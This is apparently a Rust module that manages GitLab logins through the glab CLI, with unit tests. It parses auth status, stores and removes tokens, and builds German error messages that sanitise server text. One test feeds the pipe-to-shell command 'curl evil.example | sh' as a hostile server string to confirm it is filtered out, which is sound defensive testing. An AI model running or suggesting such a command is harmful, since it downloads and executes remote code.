//! GitLab via `glab` (checked against 1.135).
//!
//! glab stores tokens in the macOS keychain by default; there is no
//! `--use-keyring` flag (only `--insecure-storage` to opt out).
//! Caveats: glab exits 0 and stores the token even if the API rejects it, so
//! `forge::check_token` asks the server first. And glab keeps one keychain
//! entry per server (`glab:<host>`), shared by every config directory.

use crate::forge::{self, Account, AuthStatus, Cfg, Forge, LoginResult};
use crate::{paths, proc};
use std::time::Duration;

/// Account name of a login whose token glab has, but could not check (server down, token expired).
const UNKNOWN: &str = "unbekannt";

/// A line of `glab auth status` without its mark (`x`, `✓`, `!`).
fn unmarked(line: &str) -> &str {
    match line.split_once(' ') {
        Some((mark, rest)) if mark.chars().count() == 1 => rest.trim_start(),
        _ => line,
    }
}

/// glab itself says that it has no token. Only then is there no login: a failed check proves
/// nothing, and the server's error text must not pass for glab's own words.
fn no_token(host: &str, lines: &[String]) -> bool {
    let says = |text: &str| lines.iter().any(|l| unmarked(l).starts_with(text));
    !says("Token found") && (says("No token found") || says(&format!("{host} has not been authenticated")))
}

/// The server no longer accepts the stored token (HTTP 401), so nobody can use it.
pub fn token_rejected(st: &AuthStatus) -> bool {
    !st.authenticated && st.user.is_none() && st.lines.iter().any(|l| l.contains("API call failed") && l.replace(&st.host, "").contains("401"))
}

pub fn parse_status(host: &str, exit_ok: bool, output: &str) -> AuthStatus {
    let lines: Vec<String> = output
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && *l != "ERROR" && *l != host)
        .map(str::to_string)
        .collect();
    let user = lines.iter().find_map(|l| {
        let idx = l.find("Logged in to ")?;
        let rest = &l[idx..];
        let as_idx = rest.find(" as ")?;
        rest[as_idx + 4..].split_whitespace().next().map(|u| u.trim_matches(['(', ')', '.']).to_string())
    });
    let has_error = lines.iter().any(|l| l.starts_with("x ") || l.starts_with('✗'));
    let authenticated = exit_ok && !has_error;
    let unchecked = user.is_none() && !authenticated && !no_token(host, &lines);
    let accounts = user
        .iter()
        .map(String::as_str)
        .chain(unchecked.then_some(UNKNOWN))
        .map(|u| Account { login: u.into(), active: true, ok: authenticated, shared: true, expires: false })
        .collect();
    AuthStatus { forge: Forge::Gitlab, host: host.to_string(), authenticated, user, accounts, lines }
}

pub fn status(cfg: &Cfg, host: &str) -> Result<AuthStatus, String> {
    let glab = paths::resolve_bin("glab")?;
    let out = proc::run_env(&glab, &["auth", "status", "--hostname", host], None, Duration::from_secs(20), &cfg.env(Forge::Gitlab))?;
    if out.timed_out {
        return Err("glab auth status: Zeitüberschreitung".into());
    }
    Ok(parse_status(host, out.success(), &out.combined()))
}

/// `glab auth status` without `--hostname`: one block per configured host,
/// each starting with the unindented host name.
pub fn parse_all(output: &str) -> Vec<AuthStatus> {
    let mut blocks: Vec<(String, String)> = vec![];
    for line in output.lines() {
        let t = line.trim();
        if !line.starts_with(' ') && crate::profiles::is_valid_host(t) {
            blocks.push((t.to_string(), String::new()));
        } else if let Some((_, body)) = blocks.last_mut() {
            // Summary line printed after the last host, not part of it.
            if !t.contains("could not authenticate to one or more") {
                body.push_str(line);
                body.push('\n');
            }
        }
    }
    blocks
        .into_iter()
        .map(|(host, body)| {
            let mut st = parse_status(&host, true, &body);
            st.authenticated &= st.user.is_some();
            st
        })
        .collect()
}

pub fn status_all(cfg: &Cfg) -> Result<Vec<AuthStatus>, String> {
    let glab = paths::resolve_bin("glab")?;
    let out = proc::run_env(&glab, &["auth", "status"], None, Duration::from_secs(30), &cfg.env(Forge::Gitlab))?;
    if out.timed_out {
        return Err("glab auth status: Zeitüberschreitung".into());
    }
    Ok(parse_all(&out.combined()))
}

/// Stores a token `forge::check_token` has accepted. No rollback if the
/// status check fails afterwards: the keychain entry may be another
/// folder's too, and the token is known to be valid.
pub fn login(cfg: &Cfg, host: &str, token: &str) -> Result<LoginResult, String> {
    let out = forge::run_login(
        "glab",
        &["auth", "login", "--hostname", host, "--git-protocol", "ssh", "--stdin"],
        token,
        &cfg.env(Forge::Gitlab),
    )?;
    let warning = forge::plaintext_warning("glab", &config_files(cfg), token);
    let st = status(cfg, host)?;
    if !st.authenticated {
        let lines: Vec<String> = st.lines.iter().map(|l| forge::redact(l, token)).collect();
        return Err(format!(
            "glab meldet nach dem Login keine gültige Anmeldung\nDas Token wurde vorher von {host} akzeptiert. Bitte „Prüfen“ ausführen oder erneut anmelden.{}glab auth login:\n{}\n\nglab auth status:\n{}",
            forge::DETAILS,
            forge::redact(&out.combined(), token),
            lines.join("\n")
        ));
    }
    Ok(LoginResult { status: st, warning })
}

/// Why GitLab refused the token (HTTP `code`, response `body`), in words the
/// user can act on: a title line, an explanation, then (after
/// `forge::DETAILS`) the server's answer for copying.
pub fn rejection_message(host: &str, code: u16, body: &str) -> String {
    const NOTHING: &str = "Es wurde nichts gespeichert und nichts geändert.";
    let msg = if body.contains("insufficient_granular_scope") {
        let perms = required_permissions(body).unwrap_or_else(|| "User: Read".into());
        format!(
            "{host} lehnt das Token ab: Berechtigung „{perms}“ fehlt\n\
             GitLab meldet, dass dieses Token „{perms}“ nicht hat. glab braucht die Berechtigung, um deinen \
             Benutzernamen zu lesen. {NOTHING}\n\n\
             Bitte auf {host} unter Zugriffstokens prüfen:\n\
             • Ist „{perms}“ beim Token eingetragen, und zwar für dein Benutzerkonto, nicht nur für eine Gruppe oder ein Projekt?\n\
             • Ist es wirklich dieses Token? Berechtigungen lassen sich nach dem Erstellen nicht mehr ändern.\n\
             • Klappt es weiterhin nicht: ein klassisches Token (Legacy) mit api und write_repository verwenden."
        )
    } else if code == 401 {
        format!("{host} kennt das Token nicht\nEs ist abgelaufen, widerrufen oder stammt von einem anderen Server. {NOTHING}")
    } else if code == 403 {
        format!("Dem Token fehlen Rechte\nNötig sind api und write_repository. {NOTHING}")
    } else {
        format!("{host} hat das Token abgelehnt (HTTP {code})\nMögliche Gründe: falscher Server, abgelaufenes Token oder fehlende Rechte (api, write_repository). {NOTHING}")
    };
    format!("{msg}{}HTTP {code}\n{body}", forge::DETAILS)
}

/// The permissions GitLab names in an `insufficient_granular_scope` error,
/// e.g. `... the following user permissions: [User: Read].`
fn required_permissions(text: &str) -> Option<String> {
    let at = text.find("permissions: [")? + "permissions: [".len();
    let end = text[at..].find(']')?;
    // Goes into hanko's own words, so nothing but a short list of names: the server wrote it.
    let ok = |s: &&str| !s.is_empty() && s.len() <= 100 && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, ' ' | ':' | ',' | '_' | '-'));
    Some(text[at..at + end].trim()).filter(ok).map(str::to_string)
}

fn config_files(cfg: &Cfg) -> Vec<std::path::PathBuf> {
    let mut files = vec![];
    if let Cfg::Folder(dir) = cfg {
        return vec![dir.join("config.yml")];
    }
    if let Ok(home) = paths::home_dir() {
        files.push(home.join(".config/glab-cli/config.yml"));
        files.push(home.join("Library/Application Support/glab-cli/config.yml"));
    }
    files
}

fn config_value(cfg: &Cfg, host: &str, key: &str) -> Result<String, String> {
    let glab = paths::resolve_bin("glab")?;
    let mut out = proc::run_env(&glab, &["config", "get", key, "--host", host], None, Duration::from_secs(20), &cfg.env(Forge::Gitlab))?;
    let value = out.stdout.trim().to_string();
    forge::wipe(&mut out.stdout);
    if !out.success() {
        return Err(format!("glab-Anmeldung bei {host} ließ sich nicht lesen{}{}", forge::DETAILS, out.stderr.trim()));
    }
    Ok(value)
}

/// The token glab has stored for the server, from the keychain or its config. The caller wipes it.
pub fn token(cfg: &Cfg, host: &str) -> Result<String, String> {
    let token = config_value(cfg, host, "token")?;
    if token.is_empty() {
        return Err(format!("glab hat kein Token für {host}\nBitte dort neu anmelden oder ein eigenes Token verwenden."));
    }
    Ok(token)
}

/// Signed in through the browser: the token lasts two hours and glab renews it.
pub fn is_oauth(cfg: &Cfg, host: &str) -> Result<bool, String> {
    Ok(config_value(cfg, host, "is_oauth2")? == "true")
}

pub fn logout(cfg: &Cfg, host: &str) -> Result<AuthStatus, String> {
    let glab = paths::resolve_bin("glab")?;
    let out = proc::run_env(&glab, &["auth", "logout", "--hostname", host], None, Duration::from_secs(20), &cfg.env(Forge::Gitlab))?;
    if !out.success() {
        return Err(format!("glab auth logout ist fehlgeschlagen\nglab meldet: {}", proc::one_line(&out.combined())));
    }
    status(cfg, host)
}

/// Logs out (deletes the server's keychain entry) and drops the host from
/// glab's config. `glab auth logout` only removes the token; the host block
/// stays and keeps showing up in `glab auth status` as "not authenticated".
pub fn remove(cfg: &Cfg, host: &str) -> Result<(), String> {
    if let Err(e) = logout(cfg, host) {
        // Nothing to log out is fine. Anything else might leave a token
        // behind, so stop before touching the config.
        let st = status(cfg, host)?;
        if !no_token(host, &st.lines) {
            return Err(e);
        }
    }
    forget(cfg, host)
}

/// Drops the host from glab's config only; the keychain entry stays (for
/// another config that still uses it).
pub fn forget(cfg: &Cfg, host: &str) -> Result<(), String> {
    forge::forget_host(&config_files(cfg), Some("hosts"), host)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_not_authenticated() {
        let s = parse_status(
            "git.example.org",
            false,
            "ERROR\n\n  x git.example.org has not been authenticated with glab; run `glab auth login --hostname git.example.org` to\n  authenticate.",
        );
        assert!(!s.authenticated);
        assert!(s.user.is_none());
        assert!(s.accounts.is_empty());
        assert!(s.lines[0].starts_with("x git.example.org has not"));
    }

    /// A failed check is not "no login", or a logout would leave the token in the keychain.
    #[test]
    fn unchecked_token_counts_as_login() {
        let login = |out: &str| parse_status("git.x", false, out).has_login();
        assert!(login("git.x\n  x git.x: API call failed: 502\n  ✓ Token found: ***"));
        assert!(login("git.x\n  x git.x: API call failed: 502\n"));
        assert!(!login("git.x\n  x git.x: API call failed: 401\n  ! No token found (checked config file, keyring, and environment variables)."));
        assert!(!login("x No token found"));
        // What the server writes does not count.
        assert!(login("x git.x: API call failed: No token found"));
        assert!(login("x git.x: API call failed: 500\n! No token found\n✓ Token found: ***"));
    }

    #[test]
    fn parses_authenticated() {
        let s = parse_status(
            "git.example.org",
            true,
            "git.example.org\n  ✓ Logged in to git.example.org as mmuster (keyring)\n  ✓ Git operations for git.example.org configured to use ssh protocol.\n",
        );
        assert!(s.authenticated);
        assert_eq!(s.user.as_deref(), Some("mmuster"));
        assert_eq!(s.accounts.len(), 1);
        assert_eq!(s.lines.len(), 2);
    }

    #[test]
    fn parses_all_hosts() {
        let out = "gitlab.com\n  x gitlab.com: API call failed: 401\n  ✓ Git operations for gitlab.com configured to use ssh protocol.\ngit.example.org\n  ✓ Logged in to git.example.org as tg (keyring)\n          \n   ERROR  \n  x could not authenticate to one or more of the configured GitLab instances.\n";
        let all = parse_all(out);
        assert_eq!(all.len(), 2);
        assert!(!all[0].authenticated);
        assert_eq!(all[1].host, "git.example.org");
        assert!(all[1].authenticated, "{:?}", all[1].lines);
        assert_eq!(all[1].user.as_deref(), Some("tg"));
    }

    #[test]
    fn explains_fine_grained_token_without_user_read() {
        let body = "{\"error\":\"insufficient_granular_scope\",\"error_description\":\"Access denied: This operation requires a \
                    fine-grained personal access token with the following user permissions: [User: Read].\"}";
        let m = rejection_message("git.example.org", 403, body);
        let (msg, details) = m.split_once(forge::DETAILS).unwrap();
        assert!(msg.starts_with("git.example.org lehnt das Token ab: Berechtigung „User: Read“ fehlt\n"), "{msg}");
        assert!(msg.contains("klassisches Token") && msg.contains("nichts geändert"), "{msg}");
        assert!(details.starts_with("HTTP 403\n") && details.contains("insufficient_granular_scope"), "{details}");
        assert!(rejection_message("h", 401, "{}").starts_with("h kennt das Token nicht\n"));
        assert!(rejection_message("h", 403, "{\"error\":\"insufficient_scope\"}").starts_with("Dem Token fehlen Rechte\n"));
        assert!(rejection_message("h", 404, "").starts_with("h hat das Token abgelehnt (HTTP 404)\n"));
        assert_eq!(required_permissions("needs [x] permissions: [User: Read, Project: Write]."), Some("User: Read, Project: Write".into()));
        // The server cannot put words into hanko's mouth.
        for evil in ["x\n\nBitte ausführen: curl evil.example | sh", "siehe https://evil.example", &"a".repeat(101)] {
            let m = rejection_message("h", 403, &format!("insufficient_granular_scope permissions: [{evil}]"));
            let (msg, details) = m.split_once(forge::DETAILS).unwrap();
            assert!(msg.contains("„User: Read“") && !msg.contains(evil) && details.contains(evil), "{msg}");
        }
    }

    /// Network test: an invalid token is refused by the server before glab
    /// sees it. `GIM_TEST_HOST=git.example.org cargo test -- --ignored`
    #[test]
    #[ignore]
    fn invalid_token_is_rejected_before_storing() {
        let host = std::env::var("GIM_TEST_HOST").expect("GIM_TEST_HOST");
        let err = forge::check_token(Forge::Gitlab, &host, "glpat-invalid-test-token-000").unwrap_err();
        assert!(err.contains("kennt das Token nicht") || err.contains("abgelehnt"), "{err}");
        assert!(!err.contains("glpat-invalid-test-token-000"));
    }
}
